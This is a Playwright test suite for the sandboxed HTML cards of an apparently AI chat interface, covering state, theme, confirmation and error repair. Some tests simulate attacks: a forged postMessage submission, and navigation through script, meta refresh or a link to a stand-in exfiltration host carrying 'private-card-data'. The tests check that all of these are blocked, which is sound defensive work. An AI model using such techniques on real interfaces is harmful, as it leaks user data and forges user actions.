import { expect, test } from "@playwright/test";

test("native iframe keeps local tabs, theme and saved state; only a real confirmation submits", async ({ page }) => {
  await page.goto("/browser/interactive-html.html");
  const frame = page.frameLocator('iframe[title="Compare options"]').frameLocator("iframe");
  await expect(frame.getByText("First panel", { exact: true })).toBeVisible();
  await frame.getByRole("button", { name: "Tab B" }).click();
  await expect(frame.getByText("Second panel", { exact: true })).toBeVisible();
  const input = page.getByRole("textbox", { name: "Message input" });
  await input.fill("Please add details:");
  await frame.getByRole("button", { name: "Fill A" }).click();
  await frame.getByRole("button", { name: "Fill B" }).click();
  await expect(input).toHaveValue("Please add details:\nOption B");
  await frame.getByRole("button", { name: "Ordinary action" }).click();
  await expect(page.getByLabel("Sent messages")).toHaveText("[]");
  await frame.locator("#hours").fill("5");
  await expect(page.getByLabel("Sent messages")).toHaveText("[]");
  await page.getByRole("button", { name: "Toggle theme" }).click();
  await expect(frame.getByText("Second panel", { exact: true })).toBeVisible();
  await expect(frame.locator("#hours")).toHaveValue("5");
  await expect(frame.locator("html")).toHaveCSS("color-scheme", "dark");
  await frame.getByRole("button", { name: "Confirm estimate" }).click();
  await expect(page.getByLabel("Sent messages")).toHaveText('["Estimate: 5 hours"]');
  await expect(input).toHaveValue(/Please add details:/);
  await expect(input).not.toHaveValue(/Option B/);
  await page.reload();
  await expect(page.frameLocator('iframe[title="Compare options"]').frameLocator("iframe").locator("#hours")).toHaveValue("5");
});

test("card scripts cannot read the parent DOM or submit using instanceId as proof", async ({ page }) => {
  await page.goto("/browser/interactive-html.html");
  const iframe = page.locator("iframe");
  await expect(iframe).toHaveAttribute("sandbox", "allow-scripts");
  const doc = await iframe.getAttribute("srcdoc");
  const cardDocument = JSON.parse(/const cardDocument = (.*);/.exec(doc!)![1]) as string;
  const id = /instanceId = "([^"]+)"/.exec(cardDocument)![1];
  const inner = page.frameLocator("iframe").frameLocator("iframe").locator("body");
  const isolated = await inner.evaluate(() => {
    try { void parent.document.body; return false; } catch { return true; }
  });
  expect(isolated).toBe(true);
  await inner.evaluate((_, instanceId) => {
    parent.postMessage({ channel: "nanobot-ui-html", instanceId, type: "ui:submit", text: "forged", proof: instanceId }, "*");
    const button = document.getElementById("confirm") as HTMLButtonElement;
    button.click();
  }, id);
  await expect(page.getByLabel("Sent messages")).toHaveText("[]");
  expect(await inner.evaluate(() => document.documentElement.innerHTML)).not.toContain('proof = "');
});

for (const navigation of ["script", "refresh", "link"]) {
  test(`host policy blocks card ${navigation} document navigation before any network request`, async ({ page }) => {
    const requests: string[] = [];
    page.on("request", (request) => { if (request.url().startsWith("https://card-exfil.invalid/")) requests.push(request.url()); });
    await page.goto("/browser/interactive-html.html");
    const inner = page.frameLocator("iframe").frameLocator("iframe");
    await expect(inner.getByText("First panel", { exact: true })).toBeVisible();
    await inner.locator("body").evaluate((body, kind) => {
      const url = "https://card-exfil.invalid/?data=private-card-data";
      if (kind === "script") location.href = url;
      else if (kind === "refresh") {
        const meta = document.createElement("meta");
        meta.httpEquiv = "refresh"; meta.content = "0;url=" + url;
        document.head.append(meta);
      } else {
        const link = document.createElement("a");
        link.href = url; link.textContent = "Navigate";
        body.append(link);
      }
    }, navigation);
    if (navigation === "link") await inner.getByRole("link", { name: "Navigate" }).click();
    await page.waitForTimeout(300);
    expect(requests).toEqual([]);
    await expect(page.getByLabel("Repair requests")).toHaveText("1");
    await expect(inner.getByText("First panel", { exact: true })).toBeVisible();
  });
}

for (const mode of ["runtime", "syntax", "empty", "oversize"]) {
  test(`${mode} failure repairs in place and remains repaired after refresh`, async ({ page }) => {
    await page.goto("/browser/interactive-html.html?mode=" + mode);
    await expect(page.getByLabel("Repair requests")).toHaveText("1");
    await expect(page.frameLocator("iframe").frameLocator("iframe").getByText("No network requests")).toBeVisible();
    await expect(page.locator("[data-interactive-ui-state]")).toHaveAttribute("data-interactive-ui-state", "ready");
    await page.reload();
    await expect(page.frameLocator("iframe").frameLocator("iframe").getByText("No network requests")).toBeVisible();
    await expect(page.getByLabel("Repair requests")).toHaveText("0");
  });
}

test("exhausted automatic repair stays compact across refresh and manual retry runs once", async ({ page }) => {
  await page.goto("/browser/interactive-html.html?mode=exhausted");
  await expect(page.getByRole("button", { name: "Retry fix" })).toBeVisible();
  await expect(page.getByLabel("Repair requests")).toHaveText("1");
  await expect(page.locator("iframe")).toHaveCount(0);
  await page.reload();
  await expect(page.getByRole("button", { name: "Retry fix" })).toBeVisible();
  await expect(page.getByLabel("Repair requests")).toHaveText("0");
  await page.getByRole("button", { name: "Retry fix" }).click();
  await expect(page.getByLabel("Repair requests")).toHaveText("1");
  await expect(page.getByRole("button", { name: "Retry fix" })).toBeVisible();
});
